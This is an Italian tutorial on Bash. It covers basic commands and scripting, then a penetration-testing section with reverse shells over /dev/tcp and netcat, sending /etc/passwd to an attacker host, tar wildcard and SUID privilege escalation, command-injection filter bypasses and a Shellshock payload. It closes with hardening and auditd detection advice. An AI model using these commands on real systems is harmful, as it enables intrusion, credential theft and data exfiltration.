---
title: "Bash: cos'è, comandi, script e uso nel pentest"
slug: bash
description: "Bash spiegato da zero: cos'è, i comandi base, script con if, for e array. Poi reverse shell, errori che portano a root e come scrivere script più sicuri."
image: /bash-linux-guida-completa.webp
draft: false
date: 2026-09-14T00:00:00.000Z
categories:
  - linux
subcategories:
  - filesystem
tags:
  - bash
  - shell
  - linux
  - terminale
  - sysadmin
lastmod: 2027-01-01T00:00:00.000Z
---
**Bash è la shell più diffusa su Linux: il programma che legge i comandi scritti nel terminale e li esegue.** Qui parti dai comandi base e arrivi a scrivere script veri. Poi il lato offensivo: reverse shell, script di root che si lasciano sfruttare e filtri da aggirare in laboratorio. Alla fine, come chiudere quelle porte.

## Che cos'è Bash

Bash è un programma che legge un comando, lo esegue e ti mostra il risultato. Il nome sta per **Bourne-Again Shell**. Programmi così si chiamano **shell**, e Bash è la più usata su Linux: la trovi già installata su Ubuntu, Debian, Kali e quasi ovunque.

È anche un linguaggio. I comandi che scrivi a mano puoi metterli in un file di testo, aggiungere condizioni e ripetizioni, e farli partire tutti insieme. Quel file è uno **script Bash**.

### Differenza tra terminale, shell e Bash

Sono tre cose diverse che si aprono insieme, per questo si confondono:

![Dal comando che scrivi al sistema che lo esegue](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM3NyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7ZmxvdyZxdW90OywgWyZxdW90O1Rlcm1pbmFsZSB8IExhIGZpbmVzdHJhIGRvdmUgc2NyaXZpIGUgbGVnZ2kmcXVvdDssICZxdW90O0Jhc2ggfCBMYSBzaGVsbDogY2FwaXNjZSBpbCBjb21hbmRvIGUgbG8gbGFuY2lhJnF1b3Q7LCAmcXVvdDtMaW51eCB8IElsIHNpc3RlbWEgY2hlIGVzZWd1ZSBpbCBwcm9ncmFtbWEmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iMzc3IiBmaWxsPSIjNmIwMDAxIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjI0IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjYyIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj4xLiBUZXJtaW5hbGU8L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSI4OCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+TGEgZmluZXN0cmEgZG92ZSBzY3JpdmkgZSBsZWdnaTwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMTA3IiB4Mj0iMjgwIiB5Mj0iMTQ1IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyNCIgeT0iMTQ3IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjE4NSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gQmFzaDwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjIxMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+TGEgc2hlbGw6IGNhcGlzY2UgaWwgY29tYW5kbyBlIGxvIGxhbmNpYTwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMjMwIiB4Mj0iMjgwIiB5Mj0iMjY4IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyNCIgeT0iMjcwIiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjMwOCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+My4gTGludXg8L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSIzMzQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTkiIGZvbnQtd2VpZ2h0PSI0MDAiIGZpbGw9IiNmZmZmZmYiPklsIHNpc3RlbWEgY2hlIGVzZWd1ZSBpbCBwcm9ncmFtbWE8L3RleHQ+Cjwvc3ZnPgo=)

Il terminale è lo schermo, la shell è chi ti ascolta, Bash è una delle shell possibili. Per sapere quale stai usando:

```bash
# La shell assegnata al tuo utente
echo $SHELL

# La versione di Bash
bash --version
```

### Bash, sh e Zsh: che cosa cambia

| Shell | Dove la trovi | Quando conta |
| --- | --- | --- |
| Bash | Quasi tutte le distribuzioni Linux | La scelta normale per gli script |
| sh | Ovunque: su Ubuntu è un collegamento a `dash` | Script essenziali e sistemi ridotti |
| Zsh | macOS e Kali Linux | Comoda da usare a mano, con più suggerimenti |

La differenza che ti blocca davvero è tra Bash e `sh`. Gli array, le doppie quadre `[[ ]]` e le connessioni con `/dev/tcp` in `dash` non esistono. Se un comando copiato da una guida fallisce senza motivo, spesso lo sta leggendo `sh`: scrivi `bash` e riprova.

Oh My Bash e Oh My Zsh non sono altre shell. Sono raccolte di temi e scorciatoie che si aggiungono a quella che hai.

### Git Bash e Bash su Windows

Su Windows hai due strade, e servono a cose diverse.

- **Git Bash** arriva con Git for Windows. È un'emulazione: hai Git e i comandi più comuni, ma lavori sempre su Windows. Va bene per i repository e per piccoli script.
- **WSL** installa un Linux vero dentro Windows, di partenza Ubuntu. È la scelta giusta per imparare Bash e per gli strumenti di sicurezza.

Per WSL apri PowerShell come amministratore, lancia questo comando e riavvia:

```powershell
wsl --install
```

### Git Bash download e primi passi

Scarica Git for Windows da `gitforwindows.org`, oppure installalo da PowerShell:

```powershell
winget install --id Git.Git -e --source winget
```

Poi apri **Git Bash** dal menu Start, oppure con il tasto destro su una cartella. All'inizio confondono due cose: i dischi si scrivono in un altro modo, quindi `C:\Users` diventa `/c/Users`, e per incollare si usa Shift+Ins, non Ctrl+V.

```bash
cd /c/Users
ls -la
git --version
```

In un test su una macchina Windows cerca questa installazione: porta con sé `bash`, `ssh` e `curl`, programmi veri che l'azienda ha già approvato.

## I comandi Bash da sapere per primi

Con questi ti muovi nel sistema, leggi i file e cerchi quello che ti serve:

| Comando | Che cosa fa |
| --- | --- |
| `pwd` | Dice in quale cartella sei |
| `ls -la` | Elenca i file, anche quelli nascosti, con i permessi |
| `cd /etc` | Entra in una cartella |
| `cat file.txt` | Mostra un file |
| `cp`, `mv`, `rm` | Copia, sposta, cancella |
| `grep testo file.txt` | Cerca un testo in un file |
| `chmod +x script.sh` | Rende eseguibile un file |
| `man bash` | Apre il manuale di Bash |

`rm` non ha un cestino: quello che cancelli è perso. Per la raccolta completa c'è la lista dei [100 comandi Linux più usati](/articoli/top-100-comandi-linux/).

### Pipe e redirezioni: unire i comandi

La **pipe** (`|`) passa il risultato di un comando a quello dopo. La **redirezione** (`>`) lo manda in un file. Tre canali hanno un numero: 0 è quello che entra, 1 il risultato, 2 gli errori.

```bash
# Solo le righe che contengono bash
cat /etc/passwd | grep bash

# Salva il risultato (sovrascrive il file)
ls > list.txt

# Aggiunge in fondo, senza cancellare
ls >> list.txt

# Risultato ed errori nello stesso file
ls /etc /missing > all.txt 2>&1

# Butta via gli errori
find / -name "*.conf" 2>/dev/null
```

Per concatenare: `&&` esegue il secondo comando solo se il primo riesce, `||` solo se fallisce, `;` in ogni caso.

## Bash scripting: scrivi il primo script

Crea un file `hello.sh` con dentro questo:

```bash
#!/bin/bash
# Saluta la persona indicata
name="$1"
echo "Hello $name"
```

La prima riga si chiama **shebang** e dice con quale programma leggere il file: `/bin/bash` è il percorso di Bash. Le righe che iniziano con `#` sono commenti. `$1` è la prima parola che scrivi dopo il nome dello script. Rendilo eseguibile e lancialo:

```bash
chmod +x hello.sh
./hello.sh Marta
```

```text
Hello Marta
```

Il `./` serve perché Bash cerca i programmi solo nelle cartelle elencate nella variabile `PATH`, e la cartella dove ti trovi di solito non c'è.

### Variabili, virgolette e input

Una variabile si crea senza spazi intorno all'uguale e si legge con il dollaro. Le virgolette decidono come:

```bash
name="Hackita"

# Stampa: Hello Hackita
echo "Hello $name"

# Stampa: Hello $name
echo 'Hello $name'

# Il risultato di un comando dentro una variabile
today=$(date +%F)

# Chiede un valore a chi usa lo script
read -rp "Address: " ip
```

Abituati a scrivere sempre `"$name"`, con le doppie. Senza, un nome con uno spazio diventa due nomi. Nella nostra prova `ls` su `report finale.txt` ha cercato due file diversi e non ne ha trovato nessuno. Più avanti vedrai che lo stesso errore può aprire una porta a un attaccante.

### Array in Bash

Un array è una lista dentro una sola variabile. Si conta da zero:

```bash
hosts=(web01 web02 db01)

# Il primo elemento: web01
echo "${hosts[0]}"

# Quanti sono: 3
echo "${#hosts[@]}"

for host in "${hosts[@]}"; do
  echo "$host"
done
```

### If, elif, else

Lo spazio dopo `[[` e prima di `]]` è obbligatorio. È la prima cosa da controllare quando un `if` non va.

```bash
file="$1"

if [[ -f "$file" ]]; then
  echo "It is a file"
elif [[ -d "$file" ]]; then
  echo "It is a folder"
else
  echo "Not found"
fi
```

| Condizione | Vera quando |
| --- | --- |
| `-f` | Il file esiste ed è un file normale |
| `-d` | Esiste ed è una cartella |
| `-z` | Il testo è vuoto |
| `==` e `!=` | I testi sono uguali o diversi |
| `-eq`, `-gt`, `-lt` | Numeri: uguale, maggiore, minore |

### Ciclo for, while e until

Il `for` ripete per ogni elemento, il `while` finché una condizione è vera, `until` finché diventa vera:

```bash
# Dieci giri
for i in {1..10}; do
  echo "$i"
done

# Ogni file di testo della cartella
for f in *.txt; do
  echo "$f"
done

# Un file letto riga per riga
while IFS= read -r host; do
  echo "$host"
done < hosts.txt

# Fino a zero
n=3
until [[ $n -eq 0 ]]; do
  n=$((n-1))
done
```

Non scrivere `for f in $(ls *.txt)`: un file con uno spazio nel nome viene spezzato in due. `*.txt` da solo fa la cosa giusta.

### Funzioni

Una funzione dà un nome a un gruppo di comandi. Dentro, `$1` è il primo valore che le passi, e `local` tiene la variabile lì dentro:

```bash
greet() {
  local name="$1"
  echo "Hello $name"
}

greet Marta
```

### Fermarsi agli errori: set, trap ed exit code

Ogni comando finisce con un numero, l'**exit code**: 0 vuol dire riuscito, tutto il resto è un problema. Lo leggi con `echo $?`. Di suo Bash prosegue anche dopo un errore. Queste righe in cima allo script lo rendono prudente:

```bash
#!/bin/bash
set -euo pipefail

tmp=$(mktemp)
trap 'rm -f "$tmp"' EXIT
```

- `-e` si ferma al primo comando che fallisce, salvo eccezioni come i comandi dentro un `if`.
- `-u` si ferma se usi una variabile che non esiste.
- `pipefail` si accorge degli errori in mezzo a una pipe: senza, `false | true` risulta riuscito.
- `trap ... EXIT` cancella il file temporaneo comunque vada a finire.

Prima di usare uno script, passalo a **ShellCheck** con `shellcheck script.sh`: trova da solo le virgolette mancanti. Per vedere ogni riga mentre viene eseguita usa `bash -x script.sh`.

## Bash nel penetration test

Su un server Linux violato Bash c'è quasi sempre, e non fa scattare allarmi per il solo fatto di esistere. Per questo è il primo strumento di chi attacca: MITRE lo cataloga come tecnica T1059.004. I comandi che seguono sono per laboratori, CTF e test autorizzati per iscritto.

### Reverse shell con Bash

In una **reverse shell** è la macchina colpita a collegarsi alla tua. Funziona spesso perché i firewall controllano chi entra più di chi esce.

![Reverse shell: è la vittima che apre la connessione](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM0MyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtBdHRhY2NhbnRlIHwgU2VydmVyIGNvbHBpdG8mcXVvdDssICZxdW90OyEgMiAmZ3Q7IDEgfCBBcHJlIHVuYSBjb25uZXNzaW9uZSB2ZXJzbyBsJiN4Mjc7YXR0YWNjYW50ZSZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBNYW5kYSB1biBjb21hbmRvLCBwZXIgZXNlbXBpbyBpZCZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCBSZXN0aXR1aXNjZSBpbCByaXN1bHRhdG8mcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iMzQzIiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjE0NiIgeTE9Ijc1IiB4Mj0iMTQ2IiB5Mj0iMzMxIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjQxNCIgeTE9Ijc1IiB4Mj0iNDE0IiB5Mj0iMzMxIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPHJlY3QgeD0iMTI1LjA5MSIgeT0iODkiIHdpZHRoPSIzMDkuODE4IiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4xLiBBcHJlIHVuYSBjb25uZXNzaW9uZSB2ZXJzbzwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjEzNCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+bCdhdHRhY2NhbnRlPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSIxNjEiIHgyPSIxNTAiIHkyPSIxNjEiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9Ijk1LjYyMyIgeT0iMTg1IiB3aWR0aD0iMzY4Ljc1NCIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjIwNyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gTWFuZGEgdW4gY29tYW5kbywgcGVyIGVzZW1waW8gaWQ8L3RleHQ+CiAgPGxpbmUgeDE9IjE0NiIgeTE9IjIzNCIgeDI9IjQxMCIgeTI9IjIzNCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTU1LjkwNyIgeT0iMjU4IiB3aWR0aD0iMjQ4LjE4NiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjI4MCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+My4gUmVzdGl0dWlzY2UgaWwgcmlzdWx0YXRvPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSIzMDciIHgyPSIxNTAiIHkyPSIzMDciIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTQ2IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5BdHRhY2NhbnRlPC90ZXh0PgogIDxyZWN0IHg9IjI4OCIgeT0iMjQiIHdpZHRoPSIyNTIiIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjQxNCIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+U2VydmVyIGNvbHBpdG88L3RleHQ+Cjwvc3ZnPgo=)

Prima mettiti in ascolto, poi esegui la seconda riga sul bersaglio:

```bash
# Sulla tua macchina
nc -lvnp <PORTA>

# Sul bersaglio
bash -c 'bash -i >& /dev/tcp/<IP>/<PORTA> 0>&1'
```

```text
Listening on 0.0.0.0 4444
Connection received on 127.0.0.1 38740
bash: no job control in this shell
prova@vm:~$ id
uid=30033(prova) gid=30033(prova) groups=30033(prova)
```

`/dev/tcp` non è un file: è Bash che, davanti a quel percorso, apre una connessione. `>&` manda lì risultati ed errori, `0>&1` prende da lì i comandi. Il `bash -c` esterno serve perché spesso il comando viene letto da `sh`, che risponde così:

```text
sh: 1: cannot create /dev/tcp/127.0.0.1/8099: Directory nonexistent
```

Se Bash non c'è ma c'è `nc`, usa una pipe con nome:

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <IP> <PORTA> >/tmp/f
```

Se non arriva niente, prova una porta che di solito può uscire, come 443 o 80.

### Rendere stabile la shell (TTY)

La shell appena ricevuta è scomoda: Ctrl+C la chiude, `su` a volte si rifiuta di partire e le frecce non vanno. Le manca una **TTY**, cioè un terminale vero. Gliela dai così:

1. Sul bersaglio: `python3 -c 'import pty; pty.spawn("/bin/bash")'`. Senza Python: `script /dev/null -qc /bin/bash`.
2. Premi Ctrl+Z per mettere la shell in pausa e tornare sulla tua macchina.
3. Sulla tua macchina: `stty raw -echo; fg`. Premi Invio.
4. Sul bersaglio: `export TERM=xterm-256color`, poi `stty rows <RIGHE> columns <COLONNE>` con i numeri che `stty size` ti dà in un altro tuo terminale.

### Porte e file senza installare niente

Sul bersaglio Nmap di solito manca. Bash sa già provare una porta e spedire un file:

```bash
# Porte aperte su una macchina interna
for p in 22 80 443 445 3306 8080; do
  timeout 1 bash -c "echo > /dev/tcp/<IP>/$p" 2>/dev/null && echo "$p open"
done

# Sulla tua macchina: ricevi
nc -lvnp <PORTA> > loot.txt

# Sul bersaglio: spedisci
cat /etc/passwd > /dev/tcp/<IP>/<PORTA>
```

Il trasferimento viaggia in chiaro. In un test vero i dati del cliente si copiano solo se il contratto lo prevede, e cifrati.

### Che cosa cercare appena entri

Tre controlli veloci, prima di lanciare strumenti rumorosi:

```bash
# Password scritte sulla riga di comando
grep -Ein "pass|-p|ssh |token|key" ~/.bash_history

# Script che puoi modificare
find / -type f -name "*.sh" -writable 2>/dev/null

# Che cosa puoi lanciare come root
sudo -l
find / -perm -4000 -type f 2>/dev/null
```

La cronologia è spesso la via più corta. Nel nostro esempio di laboratorio:

```text
2:mysql -u root -pEstate2024 clienti
3:ssh deploy@10.0.0.7
```

Una password e un altro server da provare. Per una ricerca completa passa all'[enumerazione Linux](/articoli/linux-enumeration/) o a [LinPEAS](/articoli/linux-privesc/).

### Da script sbagliato a root

Quando root lancia uno script, da `sudo` o da un [cron job](/articoli/crontab/), ogni errore dentro quello script è una possibile scalata. Leggilo cercando questi sei. Li abbiamo provati tutti su Bash 5.2:

| Che cosa trovi | Che cosa ci fai |
| --- | --- |
| `[[ $SECRET == $input ]]` senza virgolette | Scrivi `*` come password ed entri |
| `eval` con un valore tuo | Aggiungi `; id` e viene eseguito |
| `[[ "$n" -eq 0 ]]` con un valore tuo | `a[$(id >&2)]` esegue `id` |
| Un comando senza percorso intero | Metti il tuo in una cartella che viene prima nel `PATH` |
| `tar czf backup.tgz *` in una cartella dove scrivi | Crei file con nomi che `tar` legge come opzioni |
| Uno script che puoi modificare | Aggiungi una riga e aspetti |

Il primo merita attenzione, perché sembra codice corretto:

```bash
#!/bin/bash
read -rsp "Password: " input; echo
if [[ $SECRET == $input ]]; then
  echo "access granted"
fi
```

Dentro `[[ ]]`, quello che sta a destra di `==` senza virgolette è un modello, e `*` vuol dire «qualunque cosa». Con `*` siamo entrati. C'è di peggio: `S*` passa e `A*` no, quindi provando una lettera alla volta ricavi la password intera. La cura sono due virgolette: `"$input"`.

Per la wildcard di `tar`, dalla cartella dove root farà la copia:

```bash
echo 'id > /tmp/proof.txt' > run.sh
echo > '--checkpoint=1'
echo > '--checkpoint-action=exec=bash run.sh'
```

Bash sostituisce `*` con i nomi dei file, e `tar` scambia due di quei nomi per opzioni. Se lo script usa `./*` il trucco non funziona. Le altre strade sono nella guida alla [privilege escalation su Linux](/articoli/windows/).

### Bash con SUID e sudo

**SUID** è un permesso che fa girare un programma con i diritti del suo proprietario. Se `bash` lo ha ed è di root, basta questo:

```bash
# Bash con SUID
bash -p

# Bash permesso da sudo
sudo bash
```

```text
uid=30033(prova) gid=30033(prova) euid=0(root) groups=30033(prova)
```

Conta `euid=0`: agisci come root. Senza `-p` Bash rinuncia da solo a quei diritti e resti l'utente di prima. È l'errore tipico di chi trova il file giusto e pensa che non funzioni. Per gli altri programmi sfruttabili c'è [GTFOBins](/articoli/gtfobins/).

### Passare i filtri di una command injection

Se un sito passa il tuo testo a una shell ma blocca gli spazi o certe parole, Bash accetta molte forme dello stesso comando:

```bash
cat${IFS}/etc/passwd
{cat,/etc/passwd}
cat</etc/passwd
c'a't /etc/passwd
w\ho\ami
echo <BASE64> | base64 -d | bash
```

`${IFS}` contiene lo spazio, le virgolette e le barre spariscono prima dell'esecuzione. Per chi difende la lezione è chiara: un elenco di parole vietate non basta. Il testo dell'utente non deve arrivare a una shell.

### Uscire da una shell ristretta (rbash)

`rbash` è Bash con dei divieti: niente `cd`, niente `/` nei nomi dei comandi, niente redirezioni. Guarda che cosa ti resta con `compgen -c` e `echo $PATH`. Se tra i comandi permessi c'è un'altra shell, i divieti finiscono lì:

```bash
bash

# Direttamente all'accesso SSH
ssh user@<IP> -t "bash --noprofile"
```

Vale lo stesso per i programmi che aprono una shell al loro interno, come `vim` o `less`.

### Shellshock (CVE-2014-6271)

Fino alla versione 4.3, Bash eseguiva i comandi nascosti in coda a una variabile d'ambiente. Bastava una pagina web CGI (vecchio modo di far rispondere uno script a un sito) per comandare il server. Oggi lo trovi in apparati mai aggiornati e nelle CTF.

```bash
# Controllo sulla macchina: se stampa VULNERABLE, lo è
env x='() { :;}; echo VULNERABLE' bash -c 'echo test'

# Controllo da remoto
nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status.sh <IP>

# Esecuzione di un comando
curl -H 'User-Agent: () { :; }; echo; /usr/bin/id' http://<IP>/cgi-bin/status.sh
```

Su una versione attuale il primo comando stampa solo `test`.

## Difendersi: script sicuri e controlli

Quasi tutti gli attacchi qui sopra partono da uno script scritto in fretta. Per quelli che girano come root:

- **Virgolette intorno a ogni variabile**, anche a destra di `==`.
- **Niente `eval`** con valori che arrivano da fuori.
- **Controlla i numeri** prima di usarli: `case "$n" in ""|*[!0-9]*) exit 1;; esac`.
- **Percorsi interi** per i comandi, oppure `PATH=/usr/bin:/bin` nelle prime righe.
- **`./*` al posto di `*`** quando passi file a un comando.
- **Permessi**: script e cartella devono essere di root e modificabili solo da root.
- **Password fuori dagli script** e dalla riga di comando, dove finiscono nella cronologia e nell'elenco dei processi.

Cerca anche i file SUID che non riconosci: una copia di `bash` con quel permesso è una porta lasciata aperta. Guarda poi `~/.bashrc`: una riga aggiunta lì riparte a ogni nuova shell interattiva, ed è un modo semplice per restare dentro.

### Che cosa guardare nei log

La cronologia di Bash non è una prova. L'utente può spegnerla o cancellarla, e con `HISTCONTROL=ignorespace` basta uno spazio davanti al comando per non lasciare traccia. Serve qualcosa che l'utente non controlla, come `auditd`. Questa regola registra ogni programma lanciato dall'utente del server web (33 su Debian e Ubuntu):

```bash
sudo auditctl -a always,exit -F arch=b64 -S execve -F uid=33 -k web
sudo ausearch -k web -i
```

- **Una shell avviata dal server web**: `www-data` che lancia `bash` o `sh` va spiegato subito.
- **Bash con una connessione aperta verso l'esterno**: di norma non ne apre. È il segno di una reverse shell.
- **`base64 -d` seguito da `bash`**: qualcuno sta nascondendo un comando.

Blocca anche le connessioni in uscita che al server non servono. È la misura che ferma più reverse shell con meno lavoro.

## Domande frequenti su Bash

### Bash è un linguaggio di programmazione?

È una shell con un linguaggio di scripting dentro: ha variabili, condizioni, cicli e funzioni. È perfetto per mettere in fila altri programmi. Per calcoli complessi o dati strutturati conviene Python.

### Che differenza c'è tra shell e Bash?

Shell è la categoria, Bash è un modello. Anche Zsh, Fish e `sh` sono shell.

### Che cosa significa -f in un if di Bash?

Controlla che il percorso esista e sia un file normale. `if [ -f /etc/passwd ]` è vero, con `/etc` è falso perché è una cartella: per quella si usa `-d`.

### Come apro Bash in un container Docker?

Con `docker exec -it <CONTAINER> bash`. Se risponde che `bash` non esiste, l'immagine è ridotta: usa `docker exec -it <CONTAINER> sh`.

### Come creo un alias in Bash?

Scrivi `alias ll='ls -la'`. Vale fino a quando chiudi il terminale. Per tenerlo, aggiungi la stessa riga in fondo a `~/.bashrc` e apri un terminale nuovo.

### Come torno a Bash se uso Zsh?

Per provare scrivi `bash`, e con `exit` torni indietro. Per cambiare shell in modo stabile usa `chsh -s /bin/bash`, poi esci e rientra.

## Fonti

- [bash(1) - Linux manual page](https://man7.org/linux/man-pages/man1/bash.1.html)
- [Install WSL - Microsoft Learn](https://learn.microsoft.com/en-us/windows/wsl/install)
- [Command and Scripting Interpreter: Unix Shell, T1059.004 - MITRE ATT&CK](https://attack.mitre.org/techniques/T1059/004/)
